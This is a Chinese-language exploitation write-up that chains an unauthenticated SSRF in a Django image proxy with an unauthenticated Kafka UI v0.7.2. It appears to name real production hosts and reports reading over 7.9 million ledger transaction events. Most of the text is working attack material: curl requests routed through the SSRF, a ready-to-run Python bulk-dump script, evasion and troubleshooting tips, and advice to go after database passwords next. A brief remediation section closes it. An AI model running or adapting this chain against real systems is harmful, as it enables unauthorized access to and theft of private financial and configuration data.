# Kafka UI v0.7.2 未授权访问（经 SSRF 内网直达）—— 匿名读取生产 Kafka 管理面

## 1. 漏洞本质

目标生产 VPC 内运行 `kafka-ui`（provectuslabs/kafka-ui）v0.7.2：

- **未启用任何 auth**：`AUTH_TYPE` 未配置 / 为 disabled，`/api/**` 全部匿名可调，`/login` 不存在；
- **K8s 侧给 `User:ANONYMOUS` 授了权限**：多个账本 topic 的 `READ`（ALLOW），集群级 `IDEMPOTENT_WRITE`（ALLOW）；
- **仅内网可达**：`kafka.<env>.<region>.<corp-domain>` 走私有 ingress，公网 A 记录不解析。

单独看是"内网漏洞"，但目标站的自研 Django 图片代理存在未授权 SSRF（`/cdn/images/<任意hash>/?url=`），
从生产 VPC 内发起任意 http GET 并回显 2xx 响应体 —— 于是内网 Kafka 管理面变成公网匿名可读。

两层组合后的能力：**匿名 → 集群元数据 → 全量 topic → ACL → 生产账本消息流 / Kafka Connect 配置**。

## 2. 复现（全部只读 GET）

变量：`TARGET`=带 SSRF 的公网站点；`KAUI`=内网 Kafka UI 基址（如 `http://kafka.<env>.<region>.<corp-domain>`）；
`P=/cdn/images/<任意随机串>/`（hash 只是缓存键，可随意取，取新的可绕旧缓存）。

### 2.1 探活：集群列表

```bash
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters" \
  "https://$TARGET$P" -o clusters.json
```

期望 `200`，体量约 300B：

```json
[{"name":"mt-prod-kafka","defaultCluster":null,"status":"online",
  "brokerCount":3,"onlinePartitionCount":208,"topicCount":19}]
```

判据：出现 `"status":"online"` + `topicCount` 即 Kafka UI 未鉴权。

### 2.2 topic 清单与消息量

```bash
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters/mt-prod-kafka/topics" \
  "https://$TARGET$P" -o topics.json
```

期望 `200`，约 35KB：`{"pageCount":1,"topics":[{"name":"...","partitions":[{"offsetMax":N}]}]}`。
把每个 topic 的 `offsetMax` 求和 = 该 topic 现存消息总量（本例账本 topic 合计 7,925,818）。

重点挑这几类名字：

| topic 命名特征 | 价值 |
|---|---|
| `*-ledger.transaction-changed` / `*.transaction.*` | 生产资金流水（金额/状态/ownerId/reason） |
| `connect-configs` / `connect-offsets` | Kafka Connect 连接器配置（DB DSN、用户、转换器） |
| `*.webhook.dispatch` / `*.callback.*` | 回调下发队列，可还原支付/出款回调契约 |
| `reward.*` / `*.reward.*` | 奖励发放流水 |

### 2.3 ACL：判断匿名能读什么、能不能写

```bash
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters/mt-prod-kafka/acls" \
  "https://$TARGET$P" -o acls.json
```

典型命中：

```json
{"principal":"User:ANONYMOUS","resourceType":"TOPIC",
 "resourceName":"tiltrips-ledger.transaction-changed",
 "operation":"READ","permission":"ALLOW"}
```

以及集群级 `IDEMPOTENT_WRITE / ALLOW`。
**发现可写权限也只做只读取证**：写生产 Kafka 会污染资金流水与下游对账，属于不可接受副作用。

### 2.4 读消息（SSE 流，最容易踩坑的一步）

Kafka UI v0.7.2 的 `messages` 接口返回 `Content-Type: text/event-stream`，逐帧 `data:{...}`。

```bash
curl -sS --noproxy '*' --max-time 120 -G \
  --data-urlencode "url=$KAUI/api/clusters/mt-prod-kafka/topics/tiltrips-ledger.transaction-changed/messages?page=1&perPage=3&seekType=BEGINNING&keySerde=String&valueSerde=String" \
  "https://$TARGET$P" -o msgs.sse
```

响应样例（`data:` 后面是 JSON；`message.content` 又是**一个 JSON 字符串**，需要二次解析）：

```json
data:{"type":"MESSAGE","message":{"partition":1,"offset":0,"key":"17a5e865-...",
"content":"{\"payload\": {\"current\": {\"id\": \"367a8043-...\",\"type\": \"credit\",
\"amount\": \"0.09\",\"isTest\": false,\"reason\": \"collectibles_buyback\",
\"status\": \"completed\",\"baggage\": {\"tenantId\": \"monkeytilt\"},
\"ownerId\": \"17a5e865-...\"}}}"}}
```

参数含义：

- `seekType`：`BEGINNING`（从头）/ `OFFSET`（配 `seekTo`）/ `TAILING`（实时跟）；
- `perPage`：每帧批量，建议 3~100，太大易被代理超时截断；
- `keySerde` / `valueSerde`：必须显式写 `String`，否则是 base64/乱码。

### 2.5 Kafka Connect 配置面

```bash
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters/mt-prod-kafka/topics/connect-configs/messages?page=1&perPage=3&seekType=BEGINNING&keySerde=String&valueSerde=String" \
  "https://$TARGET$P" -o connects.sse
```

里面按 key 能读到每个 connector 的 properties（`database.hostname/dbname/user/password`、`table.include.list`、
`transforms`），以及 Kafka Connect 的 `session-key`（`{"key":"<REDACTED>","algorithm":"HmacSHA256"}`）。
注意：本例 connector 的 DB 密码写的是 `${env:POSTGRES_PASSWORD}` 占位符，**没直接给明文凭据** —— 如实记录，
下一步是去 Pod 环境变量/Secret 或同栈其它泄露面找值，不要把占位符当凭据。

## 3. 一键批量拖取（python）

```python
#!/usr/bin/env python3
# 用法: python kafka_ui_ssrf_dump.py <TARGET_ORIGIN> <KAUI_BASE> <CLUSTER> [topic ...]
# 依赖: requests（务必绕过系统代理 trust_env=False）
import json, sys, urllib.parse, requests

TARGET = sys.argv[1].rstrip('/')          # 如 https://tiltrips.com
KAUI   = sys.argv[2].rstrip('/')          # 如 http://kafka.mt-prod.ue2.monkeytilt.pro
CLUSTER= sys.argv[3]                      # 如 mt-prod-kafka
TOPICS = sys.argv[4:]

s = requests.Session(); s.trust_env = False; s.proxies = {}

def via_ssrf(inner_path, tag='dump'):
    """把内层 URL 整体作为 url 参数送进图片代理，返回原始响应文本"""
    inner = KAUI + inner_path
    url = f"{TARGET}/cdn/images/{tag}/"
    r = s.get(url, params={'url': inner}, timeout=180)
    return r

def sse_messages(topic, per_page=50, pages=3):
    out = []
    for p in range(1, pages + 1):
        q = (f"/api/clusters/{CLUSTER}/topics/{urllib.parse.quote(topic)}/messages"
             f"?page={p}&perPage={per_page}&seekType=BEGINNING"
             f"&keySerde=String&valueSerde=String")
        r = via_ssrf(q, tag=f'kui-{abs(hash(topic))%9999}-{p}')
        if r.status_code != 200:
            print(f"[!] {topic} p{p} -> {r.status_code} {len(r.content)}B"); break
        for line in r.text.splitlines():
            if not line.startswith('data:'):
                continue
            try:
                frame = json.loads(line[5:])
            except Exception:
                continue
            m = frame.get('message') or {}
            content = m.get('content')
            if isinstance(content, str):
                try:
                    content = json.loads(content)   # 二次解析
                except Exception:
                    pass
            out.append({'partition': m.get('partition'), 'offset': m.get('offset'),
                        'key': m.get('key'), 'value': content})
    return out

clusters = via_ssrf('/api/clusters').json()
print('clusters:', clusters)

topics = via_ssrf(f'/api/clusters/{CLUSTER}/topics').json()
for t in topics.get('topics', []):
    total = sum(p.get('offsetMax', 0) for p in t.get('partitions') or [])
    print(f"topic {t['name']:<55} messages~{total}")

acls = via_ssrf(f'/api/clusters/{CLUSTER}/acls').json()
print('acl count:', len(acls) if isinstance(acls, list) else acls)

for topic in TOPICS or ['connect-configs']:
    msgs = sse_messages(topic)
    print(f"== {topic}: {len(msgs)} messages")
    print(json.dumps(msgs[:3], ensure_ascii=False, indent=2)[:2000])
```

## 4. 判据与失败原因

| 现象 | 结论 |
|---|---|
| `/api/clusters` → 200 且 `status:online` | Kafka UI 未鉴权，成立 |
| 返回 404 且响应体 ~7KB | 是**代理自己的 404 页**，上游非 2xx（服务名/端口/路径错），不是 Kafka UI 回话 |
| 不带 `url` 参数 → 404 | 代理缓存未命中不出站（正常对照，不是漏洞消失） |
| 内层 URL 未整体编码 → perPage/seekType 丢失 | 用 `--data-urlencode` / `requests params=` 整体编码 |
| 消息 base64 / 乱码 | 未带 `keySerde=String&valueSerde=String` |
| 用内网 IP 打不通 | 网络策略常拦 IP 字面量，改内网 DNS 名 |
| `/api/clusters` 返回登录页或 401 | 该 Kafka UI 开了 auth，换别的内网无鉴权面，别爆破口令 |

## 5. 影响与边界（如实记录）

- 可读：集群/broker/topic/consumer-group/ACL 元数据、任意已授权 topic 的历史与实时消息、Connect 配置面；
- 本例读到 **7,925,818 条生产账本事务事件**（`type` credit/debit、`amount`、`status`、`reason`、`ownerId`、
  `baggage.tenantId`、`isTest` 标记）——可直接做资金流水画像与对账口径还原；
- 未直接拿到：支付通道 API Key（`COINFLOW_API_KEY` 之类）；Connect 配置里的 DB 密码为 env 占位符；
- 有 `IDEMPOTENT_WRITE` 也不得写入：会污染生产资金流水/触发下游对账与真实回调。

## 6. 修复建议

Kafka UI 侧：开启 `AUTH_TYPE=LOGIN_FORM|OAUTH`，或将其完全置于只允许运维网段访问的 NetworkPolicy + mTLS 之后；
Kafka 侧：撤销 `User:ANONYMOUS` 的一切 ACL（尤其 `IDEMPOTENT_WRITE`），启用 SASL；
根因侧：修掉图片代理的 SSRF（url 白名单 + 解析后 IP 校验 + 禁跟随重定向）。
